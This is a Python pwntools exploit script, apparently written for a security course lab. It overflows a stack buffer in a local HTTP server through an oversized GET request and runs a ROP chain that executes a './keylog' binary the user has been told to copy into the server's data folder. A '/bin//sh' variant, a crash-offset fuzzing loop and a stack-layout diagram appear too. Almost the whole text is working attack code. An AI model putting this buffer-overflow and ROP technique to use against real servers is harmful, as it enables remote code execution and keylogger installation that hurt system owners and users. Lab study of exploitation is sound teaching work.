#!/bin/python3
from pwn import *
import requests
from socket import *
import time
from struct import pack

"""
Explanation: 

"""

server_addr = "localhost"
port = 8080
input_buffer_prefix_len = 49 # The server already adds 49 bytes at the start of the input buffer ("== Request from"...)
message_prefix = b"GET /data.txt HTTP/1.1\r\n" # Start of the valid HTTP request
message_prefix_len = len(message_prefix)


### CREATE THE ATTACK PAYLOAD ###
# Padding goes here
p = b''

p += pack('<Q', 0x0000000000403538) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406220) # @ .data
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403539) # pop rax ; ret
# p += b'/bin//sh'
p += b'./keylog'

p += pack('<Q', 0x0000000000403534) # mov qword ptr [rdx], rax ; ret
p += pack('<Q', 0x0000000000403538) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403547) # xor rax, rax ; ret
p += pack('<Q', 0x0000000000403534) # mov qword ptr [rdx], rax ; ret
p += pack('<Q', 0x0000000000402820) # pop rdi ; pop rbp ; ret
p += pack('<Q', 0x0000000000406220) # @ .data
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000402599) # pop rsi ; pop rbp ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403538) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x000000000000003b) # 59
p += pack('<Q', 0x000000000040356b) # syscall
# rax moet 59 bevatten

# Build the payload
input_buffer_rbp_offset = 0x250 # The input buffer starts at original_rbp-0x250 (see disassembly)
input_buffer_prefix_len = 49 # The server already adds 49 bytes at the start of the input buffer ("== Request from"...)
correction =  0 # -144

sc1_exploit = message_prefix
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - message_prefix_len + correction
sc1_exploit += b"q" * padding_size
sc1_exploit += p
print(f"PADDING {padding_size}")
sc1_exploit += b"\r\n\r\n"

print(f"EXPLOIT: {sc1_exploit}")

with open("payload", "wb") as file:
    file.write(sc1_exploit)

input("Copy the 'keylogger' binary to 'server_data'. Input anything to continue...")

### PERFORM THE ATTACK ###
r = remote(server_addr, port)
sleep(2) # Let the server restart
remote(server_addr, port).send(sc1_exploit) # Send attack payload


# COPY FROM solution_sc1.py used as example
# Details for 'payload_to_rsp_offset':
#
# Stack representation BEFORE ROP chain injecting:
#
#                                                      ┌> original_rbp             ┌> start of vulnerable input buffer
#                                                      |                           |
#                                          |<---0x10-->|<---------0x250----------->|
# Stack: <HIGH ADDRESSES> =|======<1>======|retaddr|<2>|===========<3>=============| <LOW ADDRESSES>  (stack grow direction -->)
#                                          |           |=<5>=|=========<4>=========|
#                                          |                 |==<6>==|==<7>=|==<8>=|
#                                          |                         |<-24->|<-49->|
#                                          |                         └> start of injected payload
#                                          |                         |
# The stack RIGHT AFTER ROP hain injected: |                         |
#                                          |                         |
#                                     rsp <┐                         |
#                                          |                         |
# Stack: <HIGH ADDRESSES> =|======<1>======|retaddr|     padding     |... <LOW ADDRESSES>  (stack grow direction -->)
#                                          |<-payload_to_rsp_offset->|
#                           |  ROP chain   |
#
# Legend:
#   <--XX-->: size notation
#   ==<X>==: stack data
#     <1>: caller stack frame
#     <2>: the caller's spilled rbp
#     <3>: log_header stack frame
#     <4>: vulnerable buffer
#     <5>: callee-saved register and other local variables
#     <6>: rest of request header
#     <7>: message_prefix ("GET /data.txt HTTP/1.1\r\n")
#     <8>: input_buffer_prefix ("== Request from"...)


"""
OLD, kon makkelijker
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403547) # xor rax, rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x000000000040356b) # syscall
"""


"""
# OLD
rec = "200"
i = 0

while True:
	if "200" not in str(rec):
		break

	r = remote(server_addr, port)

	crash_payload = message_prefix
	crash_payload += b"q" * i

	crash_payload += b"\r\n\r\n"

	r.send(crash_payload) # Send crash payload
	rec = r.recvall()


	## PRINTING
	print(f"=========== SEND itr: {i} ==========")
	print(crash_payload)
	print("=========== RECEIVED ==========")
	print(rec)
	i += 1

print(f"BREAK: {i}")
"""

"""
Determine the offset start of buffer to return address, check if ROP exploit fits within the buffer overflow and the Error code: 413 Payload Too Large
rbp-0x250
ret is rbp+0x8

=> 0x254 characters of padding before the ROP instructions
"""